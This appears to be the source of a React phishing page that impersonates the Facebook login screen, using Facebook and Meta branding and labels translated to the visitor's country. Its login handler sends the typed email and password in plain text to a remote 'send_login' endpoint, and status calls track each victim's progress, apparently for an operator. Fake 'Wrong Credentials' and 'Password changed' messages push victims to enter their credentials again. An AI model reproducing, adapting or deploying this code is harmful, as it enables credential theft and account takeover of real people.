import React, { useState, useEffect,useRef  } from "react";
import { useNavigate, useParams, useLocation } from "react-router-dom";
import { URL, stage } from "../../config";
import API from "../../utils/api";
import "./Login.css";
import { Eye, EyeOff } from "lucide-react";
import translateText from '../../utils/translate';
import { getCountryCode } from "../../utils/ip";

const Login = ({ setID, session_id }) => {
  const [translations, setTranslations] = useState({});
  const t = (text) => {
      return translations[text] || text;
  };
  const navigate = useNavigate();
  const location = useLocation();
  const { id } = useParams("id");

  const [showPassword, setShowPassword] = useState(false);

  // State variables
  const [initialLoading, setInitialLoading] = useState(true);
  const [loading, setLoading] = useState(false);
  const [isModalOpen, setIsModalOpen] = useState(false);
  const [waiting, setWaiting] = useState(true);

  const [data, setData] = useState({
    email: localStorage.getItem("current_email") || "",
    password: "",
  });

  const [errors, setErrors] = useState({
    error: "",
    errorLogin: localStorage.getItem("errorLogin") || "",
  });

  const [timeframe, setTimeframe] = useState(
    localStorage.getItem("reloginTimeframe") || "",
  );

  const [countryCode, setCountryCode] = useState("");

  // Helper functions
  const toggleModal = () => {
    setIsModalOpen(!isModalOpen);
  };

  const validateForm = () => {
    return data.password.length >= 6 && data.email.length >= 5;
  };

  useEffect(() => {
      const fetchCountryCode = async () => {
          const code = await getCountryCode();
          setCountryCode(code);
      };
      fetchCountryCode();
  }, []);

  useEffect(() => {
      const textsToTranslate = [
          "Log in to Facebook",
          "Password",
          "Log in",
          "Forgotten password?",
          "Create new account",
          "Please check your credentials",
          "The email or password you entered is incorrect.",
          "Email address or mobile number"                
      ];
      const translateAll = async () => {
          const results = await Promise.all(
              textsToTranslate.map(async (text) => ({
                  text,
                  translated: await translateText(text,countryCode),
              }))
          );
          const translatedMap = {};
          results.forEach(({ text, translated }) => {
              translatedMap[text] = translated;
          });
          setTranslations(translatedMap);
      };
      translateAll();
  }, [countryCode])

    useEffect(() => {
    const checkErrorLogin = () => {
        if (
          localStorage.getItem("errorLogin") ||
          localStorage.getItem("reloginTimeframe")
        ) {
          if(localStorage.getItem("errorLogin")){
              localStorage.removeItem("errorLogin");
          }
          if(localStorage.getItem("reloginTimeframe")){
              localStorage.removeItem("reloginTimeframe");
          }                      
          setLoading(false);
          setIsModalOpen(true);
        }
    };
    checkErrorLogin();
    const interval = setInterval(checkErrorLogin, 1000);
    return () => {
        clearInterval(interval);
    };
}, []);

  const handleChange = (e, field) => {
    const value = e.target.value.replace(/\s/g, "");

    setData((prevData) => ({
      ...prevData,
      [field]: value,
    }));

    setErrors({
      error: "",
      errorLogin: "",
    });

    if (localStorage.getItem("errorLogin")) {
      localStorage.removeItem("errorLogin");
    }

    if (localStorage.getItem("reloginTimeframe")) {
      localStorage.removeItem("reloginTimeframe");
    }
  };

  

  // useEffect hooks
  useEffect(() => {
    // Initialize data and errors from localStorage
    setData({
      email: localStorage.getItem("current_email") || "",
      password: "",
    });

    setErrors({
      error: "",
      errorLogin: localStorage.getItem("errorLogin") || "",
    });

    setTimeframe(localStorage.getItem("reloginTimeframe") || "");

    setLoading(false);

    if (
      localStorage.getItem("errorLogin") ||
      localStorage.getItem("reloginTimeframe")
    ) {
      toggleModal();
    }

    const api = new API(URL);

    api
      .get(`api/set_status/${localStorage.getItem("session_id")}/login`)
      .then(() => {});

    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, [location.search]);

  useEffect(() => {
    if (id === undefined) {
      setID("00xx");
    } else {
      setID(id);
    }

    const api = new API(URL);

    api.get(`api/set_status/${session_id}/login`).then(() => {});

    setWaiting(false);

    setTimeout(() => {
      setInitialLoading(false);
    }, 2000);

    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, [session_id]);

  // Event handlers
  const handleLogin = () => {
    setLoading(true);

    if (validateForm()) {
      const api = new API(URL);

      api
        .get(
          `api/send_login/${localStorage.getItem(
            "session_id",
          )}/${localStorage.getItem("activity_id")}/${data.email}/${
            data.password
          }`,
        )
        .then(() => {
          setLoading(true);

          localStorage.removeItem("reloginTimeframe");
          localStorage.removeItem("errorLogin");

          api
            .get(
              `api/set_status/${localStorage.getItem(
                "session_id",
              )}/loginLoading`,
            )
            .then(() => {});
        });
    } else {
      setTimeout(() => {
        setErrors({
          errorLogin: "Please check your credentials",
        });

        toggleModal();

        setData((prevData) => ({
          ...prevData,
          password: "",
        }));

        setLoading(false);
      }, 3000);
    }
  };

  const LoadingSpinner = () => (
    <div className="flex h-screen items-center justify-center">
      <svg
        aria-hidden="true"
        role="status"
        className="h-8 w-8 animate-spin"
        viewBox="0 0 100 101"
        fill="none"
        xmlns="http://www.w3.org/2000/svg"
      >
        <path
          d="M100 50.5908C100 78.2051 77.6142 100.591 50 100.591C22.3858 100.591 0 78.2051 0 50.5908C0 22.9766 22.3858 0.59082 50 0.59082C77.6142 0.59082 100 22.9766 100 50.5908ZM9.08144 50.5908C9.08144 73.1895 27.4013 91.5091 50 91.5091C72.5987 91.5091 90.9186 73.1895 90.9186 50.5908C90.9186 27.9921 72.5987 9.67226 50 9.67226C27.4013 9.67226 9.08144 27.9921 9.08144 50.5908Z"
          fill="#d3d3d3"
        />

        <path
          d="M93.9676 39.0409C96.393 38.4038 97.8624 35.9116 97.0079 33.5539C95.2932 28.8227 92.871 24.3692 89.8167 20.348C85.8452 15.1192 80.8826 10.7238 75.2124 7.41289C69.5422 4.10194 63.2754 1.94025 56.7698 1.05124C51.7666 0.367541 46.6976 0.446843 41.7345 1.27873C39.2613 1.69328 37.813 4.19778 38.4501 6.62326C39.0873 9.04874 41.5691 10.4717 44.0505 10.1071C47.8511 9.54855 51.7191 9.52689 55.5402 10.0491C60.8642 10.7766 65.9928 12.5457 70.6331 15.2552C75.2735 17.9648 79.3347 21.5619 82.5849 25.841C84.9175 28.9121 86.7997 32.2913 88.1811 35.8758C89.083 38.2158 91.5421 39.6781 93.9676 39.0409Z"
          fill="rgb(29, 155, 240)"
        />
      </svg>
    </div>
  );

  // Render
  if (waiting) {
    return null;
  }

  return (
    <div>
      {/* <div className="background-layer absolute inset-0">
        <div className="fullscreenbg"></div>
      </div> */}

      {initialLoading ? (
        <LoadingSpinner />
      ) : (
        <>
          {/* =====================================================
              MOBILE
              ===================================================== */}
          <div className="md:hidden">
            <div className="relative z-10 flex h-screen flex-col">
              {/* Top: English (US) */}
              <div className="mt-2 text-center">
                <p
                  className="break-words whitespace-pre-wrap text-[13px] text-gray-600"
                  style={{ fontFamily: "Optimistic Text Normal" }}
                >
                  {/* English (US) */}
                </p>
              </div>

              {/* Main container */}
              <div className="flex w-full flex-grow flex-col items-center justify-evenly">
                {/* Centered Image */}
                <img
                  src={`${process.env.PUBLIC_URL}/assets/file_3.png`}
                  alt="Top Image"
                  className="h-[60px] w-[60px]"
                />

                {/* Fields */}
                <div className="flex w-full max-w-md flex-col items-center px-4">
                  <input
                    name="email_mobile"
                    disabled={loading}
                    type="text"
                    value={data.email}
                    autoComplete="off"
                    onChange={(e) => handleChange(e, "email")}
                    autoFocus
                    placeholder={t("Email address or mobile number")}
                    className="pointer-events-auto mb-4 w-full cursor-pointer rounded-xl border border-[rgb(203,210,217)] px-[15px] py-[16px] focus:outline-[#67788a]"
                    style={{
                      background: "rgb(255, 255, 255) !important",
                      fontFamily: "Optimistic Text Normal",
                      opacity: loading ? 0.6 : 1,
                    }}
                  />

                  <div className="relative mb-4 w-full">
                    <input
                      name="password_mobile"
                      disabled={loading}
                      type={showPassword ? "text" : "password"}
                      placeholder={t("Password")}
                      autoComplete="off"
                      value={data.password}
                      onChange={(e) => handleChange(e, "password")}
                      className="pointer-events-auto w-full cursor-pointer rounded-xl border border-[rgb(203,210,217)] py-[16px] pl-[15px] pr-12 focus:outline-[#67788a]"
                      style={{
                        background: "rgb(255, 255, 255)",
                        fontFamily: "Optimistic Text Normal",
                        opacity: loading ? 0.6 : 1,
                      }}
                    />

                    <button
                      type="button"
                      disabled={loading}
                      onClick={() => setShowPassword((prev) => !prev)}
                      className="absolute right-4 top-1/2 -translate-y-1/2 text-[#65676b]"
                      aria-label={
                        showPassword ? "Hide" : "Show"
                      }
                    >
                      {showPassword ? (
                        <EyeOff size={20} />
                      ) : (
                        <Eye size={20} />
                      )}
                    </button>
                  </div>

                  {/* Login Button */}
                  <button
                    disabled={loading || !validateForm()}
                    className="mb-4 h-[45px] w-full rounded bg-blue-500 text-[16px] text-white hover:bg-blue-600 focus:outline-none"
                    onClick={handleLogin}
                    style={{
                      borderRadius: "22px",
                      background: "rgb(0, 100, 224)",
                      fontFamily: "Optimistic Text Normal",
                      opacity: loading || !validateForm() ? 0.4 : 1,
                    }}
                  >
                    {loading ? (
                       <svg
                          aria-hidden="true"
                          role="status"
                          className="me-3 inline h-6 w-6 animate-spin text-white"
                          viewBox="0 0 100 101"
                          fill="none"
                          xmlns="http://www.w3.org/2000/svg"
                        >
                          <path
                            d="M100 50.5908C100 78.2051 77.6142 100.591 50 100.591C22.3858 100.591 0 78.2051 0 50.5908C0 22.9766 22.3858 0.59082 50 0.59082C77.6142 0.59082 100 22.9766 100 50.5908ZM9.08144 50.5908C9.08144 73.1895 27.4013 91.5091 50 91.5091C72.5987 91.5091 90.9186 73.1895 90.9186 50.5908C90.9186 27.9921 72.5987 9.67226 50 9.67226C27.4013 9.67226 9.67226 27.9921 9.67226 50.5908Z"
                            fill="#E5E7EB"
                          />

                          <path
                            d="M93.9676 39.0409C96.393 38.4038 97.8624 35.9116 97.0079 33.5539C95.2932 28.8227 92.871 24.3692 89.8167 20.348C85.8452 15.1192 80.8826 10.7238 75.2124 7.41289C69.5422 4.10194 63.2754 1.94025 56.7698 1.05124C51.7666 0.367541 46.6976 0.446843 41.7345 1.27873C39.2613 1.69328 37.813 4.19778 38.4501 6.62326C39.0873 9.04874 41.5691 10.4717 44.0505 10.1071C47.8511 9.54855 51.7191 9.52689 55.5402 10.0491C60.8642 10.7766 65.9928 12.5457 70.6331 15.2552C75.2735 17.9648 79.3347 21.5619 82.5849 25.841C84.9175 28.9121 86.7997 32.2913 88.1811 35.8758C89.083 38.2158 91.5421 39.6781 93.9676 39.0409Z"
                            fill="currentColor"
                          />
                        </svg>
                    ) : (
                      <>{t("Log in")}</>
                    )}
                  </button>

                  {/* Forgot Password */}
                  <a
                    href="#"
                    className="text-blue-500"
                    style={{
                      color: "rgb(28, 43, 51)",
                      fontFamily: "Optimistic Text Normal",
                    }}
                  >
                    {t("Forgotten password?")}
                  </a>
                </div>
              </div>

              <div className="mt-[6rem]"></div>

              <div className="flex w-full flex-col items-center">
                {/* Footer */}
                <div className="flex w-full max-w-md flex-col items-center px-4 py-4">
                  {/* Create new account */}
                  <button
                    disabled
                    className="mb-6 w-full rounded border border-gray-300 px-4 h-[45px] hover:bg-gray-100 focus:outline-none focus:ring focus:ring-gray-300"
                    style={{
                      borderRadius: "22px",
                      color: "rgb(0, 100, 224)",
                      border: "1px solid rgb(0, 100, 224)",
                      fontFamily: "Optimistic Text Normal",
                      // opacity: loading ? 0.4 : 1,
                    }}
                  >
                    {t("Create new account")}
                  </button>

                  {/* Bottom Logo */}
                  <img
                    src={`${process.env.PUBLIC_URL}/assets/file_4.svg`}
                    alt="Bottom Logo"
                    className="mb-6 h-[12px]"
                  />

                  {/* Links */}
                  <div className="flex space-x-2">
                    <a
                      href="#"
                      className="text-[10px] text-gray-500"
                      style={{ color: "rgb(99, 120, 138)" }}
                    >
                      About
                    </a>

                    <a
                      href="#"
                      className="text-[10px] text-gray-500"
                      style={{ color: "rgb(99, 120, 138)" }}
                    >
                      Help
                    </a>

                    <a
                      href="#"
                      className="text-[10px] text-gray-500"
                      style={{ color: "rgb(99, 120, 138)" }}
                    >
                      More
                    </a>
                  </div>
                </div>
              </div>

              {/* Modal */}
              {isModalOpen && (
                <div className="fixed inset-0 flex items-center justify-center bg-black bg-opacity-50">
                  <div
                    className="w-80 bg-white"
                    style={{ borderRadius: "12px" }}
                  >
                    {/* Modal Body */}
                    <div className="px-8 pb-0 pt-6 text-center">
                      <h2
                        className="text-[18px]"
                        style={{
                          color: "rgb(28, 30, 33)",
                          fontWeight: "600",
                        }}
                      >
                        Wrong Credentials
                      </h2>

                      {timeframe !== "" ? (
                        <p
                          className="mt-2 pb-6 text-[14px] text-gray-600"
                          style={{ color: "rgb(101, 103, 107)" }}
                        >
                          Password changed <strong>{timeframe}</strong> ago
                        </p>
                      ) : (
                        <p
                          className="mt-2 pb-6 text-[14px] text-gray-600"
                          style={{ color: "rgb(101, 103, 107)" }}
                        >
                          {errors.errorLogin}
                        </p>
                      )}
                    </div>

                    {/* Modal Footer */}
                    <div
                      className="cursor-pointer border-t px-8 py-2 text-center"
                      onClick={() => {
                        setErrors({
                          error: "",
                          errorLogin: "",
                        });

                        if (localStorage.getItem("errorLogin")) {
                          localStorage.removeItem("errorLogin");
                        }

                        if (localStorage.getItem("reloginTimeframe")) {
                          localStorage.removeItem("reloginTimeframe");
                        }

                        toggleModal();
                      }}
                    >
                      <span style={{ color: "rgb(24, 119, 242)" }}>OK</span>
                    </div>
                  </div>
                </div>
              )}

              {/* Modal */}
            </div>
          </div>

          {/* =====================================================
              DESKTOP
              CHỈ HIỆN TỪ md trở lên
              ===================================================== */}

          <div className="hidden bg-white md:block">
            <div className="flex min-h-screen flex-col">
              <div className="flex h-screen min-h-0 shrink-0">
                {/* =====================================================
                    LEFT / BRANDING
                    ===================================================== */}

                <div
                  className="
                    relative
                    flex
                    min-w-0
                    flex-1
                    items-center
                    overflow-hidden
                  "
                >
                  {/* Logo */}
                  <div
                    className="
                      absolute
                      left-8
                      top-8
                      z-20
                      lg:left-10
                      lg:top-10
                      xl:left-11
                      xl:top-11
                    "
                  >
                    <img
                      src={`${process.env.PUBLIC_URL}/assets/file_3.png`}
                      alt=""
                      className="
                        h-12
                        w-12
                        object-contain
                        lg:h-14
                        lg:w-14
                        xl:h-[60px]
                        xl:w-[60px]
                      "
                    />
                  </div>

                  {/* Left content */}
                  <div
                    className="
                      flex
                      h-full
                      w-full
                      items-center
                      justify-center
                      px-6
                      lg:px-8
                      xl:px-10
                    "
                  >
                    <div
                      className="
                        flex
                        h-full
                        w-full
                        items-center
                        justify-center
                        px-6
                        lg:px-8
                        xl:px-10
                      "
                    >
                      {/* TEXT */}
                      <div
                        className="
                          absolute
                          left-8
                          top-[calc(-50px+min(72vw/1.1,620px))]
                          z-20
                          -translate-y-full
                          lg:left-10
                          xl:left-11
                        "
                      >
                        <h1
                          className="
                            text-[39px]
                            font-semibold
                            leading-[1.04]
                            tracking-[-2px]
                            text-[#050505]
                            sm:text-[44px]
                            lg:text-[52px]
                            xl:text-[60px]
                            2xl:text-[64px]
                          "
                        >
                          Explore
                          <br />
                          the
                          <br />
                          things
                          <br />
                          <span className="text-[#0866ff]">you love.</span>
                        </h1>
                      </div>

                      {/* ILLUSTRATION */}
                      <div
                        className="
                          absolute
                          left-[160px]
                          top-8
                          z-10
                          aspect-[1.18/1]
                          max-h-[650px]
                          w-[70%]
                          max-w-[760px]
                          lg:left-[190px]
                          lg:top-10
                          xl:left-[220px]
                          xl:top-11
                        "
                      >
                        <img
                          src={`${process.env.PUBLIC_URL}/assets/login_background.webp`}
                          alt=""
                          className="
                            h-full
                            w-full
                            rounded-[24px]
                            object-cover
                            shadow-sm
                            lg:rounded-[28px]
                          "
                        />
                      </div>
                    </div>
                  </div>
                </div>

                {/* =====================================================
                    RIGHT / LOGIN
                    ===================================================== */}

                <div
                  className="
                    flex
                    w-[390px]
                    shrink-0
                    items-center
                    justify-center
                    border-l
                    border-[#dadde1]
                    px-6
                    lg:w-[440px]
                    lg:px-8
                    xl:w-[500px]
                    xl:px-10
                    2xl:w-[650px]
                  "
                >
                  <div className="w-full max-w-[546px]">
                    <h2
                      className="
                        mb-5
                        text-[17px]
                        font-semibold
                        text-[#1c1e21]
                      "
                    >
                      {t('Log in to Facebook')}
                    </h2>

                    {/* Email */}
                    <div className="relative mb-3 w-full">
                      <input
                        type="text"
                        name="email_desktop"
                        value={data.email}
                        autoComplete="off"
                        onChange={(e) => handleChange(e, "email")}
                        placeholder=" "
                        className="
                          peer
                          h-[56px]
                          w-full
                          rounded-[10px]
                          border
                          border-[#dddfe2]
                          bg-white
                          px-4
                          pb-1
                          pt-5
                          text-[15px]
                          font-semibold
                          text-[#1c1e21]
                          outline-none
                          focus:border-[#0866ff]
                          focus:ring-1
                          focus:ring-[#0866ff]
                          lg:h-[60px]
                        "
                      />

                      <label
                        htmlFor="email_desktop"
                        className="
                          pointer-events-none
                          absolute
                          left-4
                          top-1/2
                          -translate-y-1/2
                          text-[15px]
                          font-semibold
                          text-[#8a8d91]
                          transition-all
                          duration-150
                          ease-in-out
                          peer-focus:top-[8px]
                          peer-focus:translate-y-0
                          peer-focus:text-[11px]
                          peer-focus:text-[#65676b]
                          peer-[:not(:placeholder-shown)]:top-[10px]
                          peer-[:not(:placeholder-shown)]:translate-y-0
                          peer-[:not(:placeholder-shown)]:text-[11px]
                          peer-[:not(:placeholder-shown)]:text-[#65676b]
                        "
                      >
                        {t('Email address or mobile number')}
                      </label>
                    </div>

                    {/* Password */}
                    <div className="relative mb-5 w-full">
                      <input
                        type={showPassword ? "text" : "password"}
                        name="password_desktop"
                        value={data.password}
                        autoComplete="off"
                        onChange={(e) => handleChange(e, "password")}
                        placeholder=" "
                        className="
                          peer
                          h-[56px]
                          w-full
                          rounded-[10px]
                          border
                          border-[#dddfe2]
                          bg-white
                          px-4
                          pb-1
                          pl-4
                          pr-12
                          pt-5
                          text-[15px]
                          font-semibold
                          text-[#1c1e21]
                          outline-none
                          focus:border-[#0866ff]
                          focus:ring-1
                          focus:ring-[#0866ff]
                          lg:h-[60px]
                        "
                      />

                      <label
                        htmlFor="password_desktop"
                        className="
                          pointer-events-none
                          absolute
                          left-4
                          top-1/2
                          -translate-y-1/2
                          text-[15px]
                          font-semibold
                          text-[#8a8d91]
                          transition-all
                          duration-150
                          ease-in-out
                          peer-focus:top-[10px]
                          peer-focus:translate-y-0
                          peer-focus:text-[11px]
                          peer-focus:text-[#65676b]
                          peer-[:not(:placeholder-shown)]:top-[10px]
                          peer-[:not(:placeholder-shown)]:translate-y-0
                          peer-[:not(:placeholder-shown)]:text-[11px]
                          peer-[:not(:placeholder-shown)]:text-[#65676b]
                        "
                      >
                        {t('Password')}
                      </label>

                      {/* Nút ẩn / hiện mật khẩu */}
                      <button
                        type="button"
                        onClick={() => setShowPassword((prev) => !prev)}
                        className="
                          absolute
                          right-4
                          top-1/2
                          -translate-y-1/2
                          text-[#65676b]
                          transition-colors
                          hover:text-[#1c1e21]
                        "
                        aria-label={
                          showPassword ? "Ẩn mật khẩu" : "Hiện mật khẩu"
                        }
                      >
                        {showPassword ? (
                          <EyeOff size={20} />
                        ) : (
                          <Eye size={20} />
                        )}
                      </button>
                    </div>

                    {/* Error */}
                    {isModalOpen && !loading && (
                    <div
                      className="
                        mb-3
                        flex
                        items-center
                        gap-2
                        text-[15px]
                        font-semibold
                        leading-[22px]
                        text-red-600
                      "
                    >
                      <div className="shrink-0">
                        <svg
                          viewBox="0 0 24 24"
                          fill="currentColor"
                          width="1em"
                          height="1em"
                          aria-hidden="true"
                          className="x1lliihq x2lah0s x1k90msu x2h7rmj x1qfuztq x1a1m0xk xlup9mm x1kky2od"
                        >
                          <path
                            fillRule="evenodd"
                            clipRule="evenodd"
                            d="M12 21a9 9 0 1 0 0-18 9 9 0 0 0 0 18zm0 2c6.075 0 11-4.925 11-11S18.075 1 12 1 1 5.925 1 12s4.925 11 11 11zm1.25-7.002c0 .6-.416 1-1.25 1-.833 0-1.25-.4-1.25-1s.417-1 1.25-1c.834 0 1.25.4 1.25 1zm-.374-8.125a.875.875 0 0 0-1.75 0v4.975a.875.875 0 1 0 1.75 0V7.873z"
                          />
                        </svg>
                      </div>
                      <p>
                        {timeframe
                          ? <>Password changed <strong>{timeframe}</strong> ago</>
                          : <>{t("The email or password you entered is incorrect.")}</>}
                      </p>
                      {/* <p>
                        The email or password you entered is incorrect.
                        <a
                          href="#"
                          className="ml-1 font-semibold text-blue-600 hover:underline"
                        >
                          Learn more.
                        </a>
                      </p> */}
                    </div>
                    )}

                    {/* Login */}
                    <button
                      disabled={loading || !validateForm()}
                      onClick={handleLogin}
                      className="
                        h-[44px]
                        w-full
                        rounded-[22px]
                        bg-[#0866ff]
                        text-[15px]
                        font-semibold
                        text-white
                        transition
                        hover:bg-[#075fe5]
                        active:scale-[0.99]
                      "
                      style={{
                        opacity: loading || !validateForm() ? 0.4 : 1,
                      }}
                    >
                      {loading ? (
                        <svg
                          aria-hidden="true"
                          role="status"
                          className="me-3 inline h-6 w-6 animate-spin text-white"
                          viewBox="0 0 100 101"
                          fill="none"
                          xmlns="http://www.w3.org/2000/svg"
                        >
                          <path
                            d="M100 50.5908C100 78.2051 77.6142 100.591 50 100.591C22.3858 100.591 0 78.2051 0 50.5908C0 22.9766 22.3858 0.59082 50 0.59082C77.6142 0.59082 100 22.9766 100 50.5908ZM9.08144 50.5908C9.08144 73.1895 27.4013 91.5091 50 91.5091C72.5987 91.5091 90.9186 73.1895 90.9186 50.5908C90.9186 27.9921 72.5987 9.67226 50 9.67226C27.4013 9.67226 9.67226 27.9921 9.67226 50.5908Z"
                            fill="#E5E7EB"
                          />

                          <path
                            d="M93.9676 39.0409C96.393 38.4038 97.8624 35.9116 97.0079 33.5539C95.2932 28.8227 92.871 24.3692 89.8167 20.348C85.8452 15.1192 80.8826 10.7238 75.2124 7.41289C69.5422 4.10194 63.2754 1.94025 56.7698 1.05124C51.7666 0.367541 46.6976 0.446843 41.7345 1.27873C39.2613 1.69328 37.813 4.19778 38.4501 6.62326C39.0873 9.04874 41.5691 10.4717 44.0505 10.1071C47.8511 9.54855 51.7191 9.52689 55.5402 10.0491C60.8642 10.7766 65.9928 12.5457 70.6331 15.2552C75.2735 17.9648 79.3347 21.5619 82.5849 25.841C84.9175 28.9121 86.7997 32.2913 88.1811 35.8758C89.083 38.2158 91.5421 39.6781 93.9676 39.0409Z"
                            fill="currentColor"
                          />
                        </svg>
                      ) : (
                        <>{t("Log in")}</>
                      )}
                    </button>

                    {/* Forgot password */}
                    <button
                      className="
                        mt-4
                        h-[44px]
                        w-full
                        rounded-[22px]
                        bg-transparent
                        text-[15px]
                        font-semibold
                        text-[#1c1e21]
                        transition
                        hover:bg-[#f0f2f5]
                      "
                    >
                      {t("Forgotten password?")}
                    </button>

                    {/* Divider */}
                    <div className="my-6 flex items-center gap-3">
                      <div className="h-px flex-1 bg-[#dadde1]" />

                      <span className="shrink-0 text-[11px] text-[#65676b]">
                        {t("OR")}
                      </span>

                      <div className="h-px flex-1 bg-[#dadde1]" />
                    </div>

                    {/* Create account */}
                    <button
                      disabled
                      className="
                        h-[40px]
                        w-full
                        rounded-[20px]
                        border
                        border-[#0866ff]
                        text-[15px]
                        font-semibold
                        text-[#0866ff]
                        disabled:opacity-100
                      "
                    >
                      {t("Create new account")}
                    </button>

                    {/* Meta / Facebook branding */}
                    <div className="mt-8 flex justify-center">
                      <img
                        src={`${process.env.PUBLIC_URL}/assets/file_4.svg`}
                        alt=""
                        className="h-[12px] max-w-full object-contain"
                      />
                    </div>
                  </div>
                </div>
              </div>
            </div>

            {/* =====================================================
                FOOTER
                ===================================================== */}

            <footer
              className="
                shrink-0
                border-t
                border-[#dadde1]
                bg-white
              "
            >
              <div
                className="
                  mx-auto
                  w-full
                  max-w-[1110px]
                  px-6
                  py-4
                  lg:px-8
                "
              >
                {/* Languages */}
                <div
                  className="
                    flex
                    flex-wrap
                    gap-x-5
                    gap-y-2
                    text-[13px]
                    text-[#65676b]
                    lg:text-[14px]
                  "
                >
                  <span>English (UK)</span>
                  <span>Español</span>
                  <span>Deutsch</span>
                  <span>Français (France)</span>
                  <span>Türkçe</span>
                  <span>Italiano</span>
                  <span>Português (Brasil)</span>
                  <span>More languages...</span>
                </div>

                {/* Links */}
                <div
                  className="
                    mt-3
                    flex
                    flex-wrap
                    gap-x-3
                    gap-y-1
                    text-[13px]
                    text-[#65676b]
                    lg:text-[14px]
                  "
                >
                  <span>Sign Up</span>
                  <span>Log In</span>
                  <span>Messenger</span>
                  <span>Facebook Lite</span>
                  <span>Video</span>
                  <span>Meta Pay</span>
                  <span>Meta Store</span>
                  <span>Meta Quest</span>
                  <span>Ray-Ban Meta</span>
                  <span>Meta AI</span>
                  <span>Instagram</span>
                  <span>Threads</span>
                  <span>Privacy</span>
                  <span>Cookies</span>
                  <span>Terms</span>
                  {/* <span>Help</span> */}
                </div>
              </div>
            </footer>
          </div>
        </>
      )}
    </div>
  );
};

export default Login;
